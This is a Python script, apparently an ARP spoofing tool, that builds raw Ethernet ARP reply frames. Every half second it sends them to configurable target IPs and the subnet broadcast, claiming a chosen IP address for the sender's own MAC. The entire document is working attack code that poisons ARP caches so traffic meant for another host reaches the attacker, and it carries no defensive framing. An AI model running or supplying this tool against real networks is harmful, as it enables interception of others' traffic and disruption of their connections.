#!/usr/bin/env python3
# Gratuitous ARP: claim CLAIM_IP for our MAC, aimed at TARGET_IP (and broadcast).
import socket, struct, time, fcntl, sys
import os
IFACE = os.environ.get("ARP_IFACE","eth0")
CLAIM_IP = os.environ.get("ARP_CLAIM","192.168.100.101")
TARGETS = os.environ.get("ARP_TARGETS","192.168.100.100").split(",")
def mac(iface):
    with open("/sys/class/net/%s/address" % iface) as f:
        return bytes(int(x,16) for x in f.read().strip().split(":"))
def ip2b(ip):
    return socket.inet_aton(ip)
def arp_frame(our_mac, spa, tpa, tha=b"\xff"*6):
    eth = tha + our_mac + struct.pack(">H", 0x0806)
    arp = struct.pack(">HHBBH", 1, 0x0800, 6, 4, 2) + our_mac + ip2b(spa) + tha + ip2b(tpa)
    return eth + arp
def main():
    om = mac(IFACE)
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0806))
    s.bind((IFACE, 0))
    print("[*] arp spoof %s -> %s, targets %s" % (CLAIM_IP, om.hex(), TARGETS), flush=True)
    while True:
        for t in TARGETS:
            try: s.send(arp_frame(om, CLAIM_IP, t))
            except Exception as e: pass
        try: s.send(arp_frame(om, CLAIM_IP, "192.168.100.255"))
        except Exception: pass
        time.sleep(0.5)
if __name__ == "__main__":
    main()
